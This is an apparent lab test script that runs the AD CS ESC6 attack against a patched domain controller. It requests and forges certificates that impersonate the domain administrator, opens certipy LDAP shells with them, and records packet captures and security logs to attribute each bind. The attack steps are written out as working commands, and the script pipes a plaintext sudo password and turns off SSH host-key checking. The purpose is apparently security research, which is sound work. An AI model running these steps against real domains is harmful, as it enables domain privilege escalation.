#!/usr/bin/env bash
# R3b block 4a, rows 15 and 81: ESC6b over Schannel on the patched pair, with
# per-certificate attribution. Every LDAPS bind is captured with tcpdump on
# Kali; the client Certificate message in the TLS 1.2 handshake names the
# serial of the certificate that made that bind. The 4624 export covers the
# same window so the account and time can be tied to the captured serial.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/../r3/lib.sh"
OUT="$BASE/evidence/03-attacks/esc6/block4a"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-25-dc-security-events.ps1
kali "mkdir -p /tmp/r3/$BR"
LOG="$OUT/15-81-run.log"; : > "$LOG"
lg() { log "$*" | tee -a "$LOG"; }

wait_crl() { local d=$(( $(date +%s) + 2100 )) out
  while [ "$(date +%s)" -lt "$d" ]; do
    out=$(gc "$CA01_NAME" 120000 -Command "\$t=(Get-Item 'C:\Windows\System32\CertSrv\CertEnroll\LAB-CA01-CA.crl' -ErrorAction SilentlyContinue).LastWriteTime; certutil -CRL | Out-Null; \$t2=(Get-Item 'C:\Windows\System32\CertSrv\CertEnroll\LAB-CA01-CA.crl' -ErrorAction SilentlyContinue).LastWriteTime; if (\$t2 -and \$t2 -gt (Get-Date).AddMinutes(-3)) {'CA_WARM'} else {'CA_COLD'}")
    printf '%s' "$out" | grep -q CA_WARM && { lg "CA warm"; return 0; }
    lg "CA cold, 45s"; sleep 45
  done; return 1; }

req_retry() { local out="$1"; shift; local i
  for i in $(seq 1 16); do
    req_user "$out" "$@"
    kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0
    lg "  req $out attempt $i not issued"; sleep 75
  done; return 1; }

ldaps_capture() { # ldaps_capture <pfx> <tag>
  local pfx="$1" tag="$2"
  kali "cd /tmp/r3/$BR && rm -f $tag.pcap $tag-clientcert.txt; (timeout 150 sh -c 'echo kali | sudo -S tcpdump -i eth1 -U -w $tag.pcap tcp port 636' >/dev/null 2>&1 &); sleep 4; printf 'whoami\\nexit\\n' | timeout 120 certipy auth -pfx $pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-$tag.txt 2>&1; echo RC=\$? >> ldap-$tag.txt; sleep 4; echo kali | sudo -S pkill -f $tag.pcap >/dev/null 2>&1; sleep 1; tshark -r $tag.pcap -Y 'tls.handshake.type==11 && ip.src==10.0.0.50' -T fields -e x509af.serialNumber -e x509sat.printableString 2>/dev/null | head -4 > $tag-clientcert.txt; echo PCAP_CLIENT_SERIALS=\$(tr '\n' '|' < $tag-clientcert.txt) >> ldap-$tag.txt"
}

cell() { # cell <pfx> <cmm> <tag> <expected note>
  local pfx="$1" cmm="$2" tag="$3"
  lg "cell $tag CMM $cmm"
  set_dc 2 "$cmm" "$tag" | tail -3 | tee -a "$LOG"
  local t0 t1
  t0=$(gc "$DC01_NAME" 60000 -Command "Get-Date -Format 'dd/MM/yyyy HH:mm:ss'" | tr -d '\r' | grep -aE '^[0-9]{2}/' | tail -1)
  ldaps_capture "$pfx" "$tag"
  t1=$(gc "$DC01_NAME" 60000 -Command "Get-Date -Format 'dd/MM/yyyy HH:mm:ss'" | tr -d '\r' | grep -aE '^[0-9]{2}/' | tail -1)
  kali "echo DC_TIME_WINDOW=$t0..$t1 >> ldap-$tag.txt"
  lg "  dc time: $t0 .. $t1"
  lg "  state: $(grep -aE 'after_scbe|after_cmm_hex' "$OUT/state-dc-$tag.txt" 2>/dev/null | tr '\n' ' ')"
  lg "  result: $(kali "grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=' ldap-$tag.txt | head -3 | tr '\n' ' '")"
  lg "  pcap: $(kali "cat $tag-clientcert.txt 2>/dev/null | tr '\n' ' '")"
}

# --- 1. DC at SCBE=2, CA ESC6 flag on (module EditFlags 0x35014E) ---
lg "1. DC SCBE=2, CA flag on"
set_dc 2 '' 4a-scbe2 | tail -2 | tee -a "$LOG"
set_ca 0x35014E off 4a-flag-on | tail -3 | tee -a "$LOG"
grep -aE 'module_EditFlags_hex|bit_0x40000|certsrv_status|module_Disable' "$OUT/state-ca-4a-flag-on.txt" 2>/dev/null | tee -a "$LOG"
wait_crl || lg "CRL warm wait failed"

# --- 2. plain ESC6 certificate (User + san:upn=administrator) ---
lg "2. request plain ESC6 cert"
req_retry plain -upn administrator@lab.local && lg "plain issued"
cert_inspect plain
kali "cat plain-carrier.txt; openssl x509 -in plain.pem -noout -serial -subject -ext subjectAltName 2>/dev/null" | tee -a "$LOG"

# --- 3. row 81: plain cert at CMM 0x4 (and the 0x18 / 0x1F controls) ---
lg "3. plain ESC6 cert at CMM 0x18 / 0x4 / 0x1F"
for cmm in 0x18 0x4 0x1F; do cell plain.pfx "$cmm" "plain-cmm-$cmm"; done

# --- 4. row 15: forged cert (SAN UPN administrator, SID extension alice) ---
lg "4. forged cert at CMM 0x18 and 0x1F"
SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$KALI" \
  "cat > /tmp/r3/$BR/forge-sid-alice.pfx" < "$BASE/evidence/03-attacks/esc6/kali/esc6/forge-sid-alice.pfx" 2>/dev/null
cert_inspect forge-sid-alice
kali "cat forge-sid-alice-carrier.txt; openssl x509 -in forge-sid-alice.pem -noout -serial -subject -issuer -ext subjectAltName 2>/dev/null" | tee -a "$LOG"
for cmm in 0x18 0x1F; do cell forge-sid-alice.pfx "$cmm" "forge-cmm-$cmm"; done

# --- 5. raw 4624 / 4768 for the window ---
lg "5. security events export"
gc "$DC01_NAME" 240000 -Command "& 'C:\lab\r3-25-dc-security-events.ps1' -Minutes 45 -Tag 4a" | tail -2 | tee -a "$LOG"
pull "$DC01_NAME" 'C:\lab\export\r3-sec-4a.xml' "$OUT/sec-4a.xml"

# --- 6. restore CA flag and DC CMM ---
lg "6. restore flag off (no restart: the next item restarts CertSvc), CMM 0x18"
set_ca 0x31014E off 4a-flag-off norestart | tail -2 | tee -a "$LOG"
set_dc 2 0x18 4a-restore | tail -2 | tee -a "$LOG"

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali" 2>/dev/null || true
{
  echo "rows 15/81 ESC6b Schannel per-cert attribution, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- CA state ---"; grep -aE 'module_EditFlags|bit_0x40000|DisableExtensionList' "$OUT/state-ca-4a-flag-on.txt" 2>/dev/null
  echo "--- plain cert ---"; cat "$OUT/kali/plain-carrier.txt" 2>/dev/null; grep -aE '^serial' -i "$OUT/kali/plain-cert.txt" 2>/dev/null | head -2
  echo "--- forged cert ---"; cat "$OUT/kali/forge-sid-alice-carrier.txt" 2>/dev/null
  for t in plain-cmm-0x18 plain-cmm-0x4 plain-cmm-0x1F forge-cmm-0x18 forge-cmm-0x1F; do
    echo "--- $t ---"
    grep -aE 'after_scbe|after_cmm_hex' "$OUT/state-dc-$t.txt" 2>/dev/null
    grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=|PCAP_CLIENT_SERIALS' "$OUT/kali/ldap-$t.txt" 2>/dev/null | head -6
  done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM15_81_DONE"
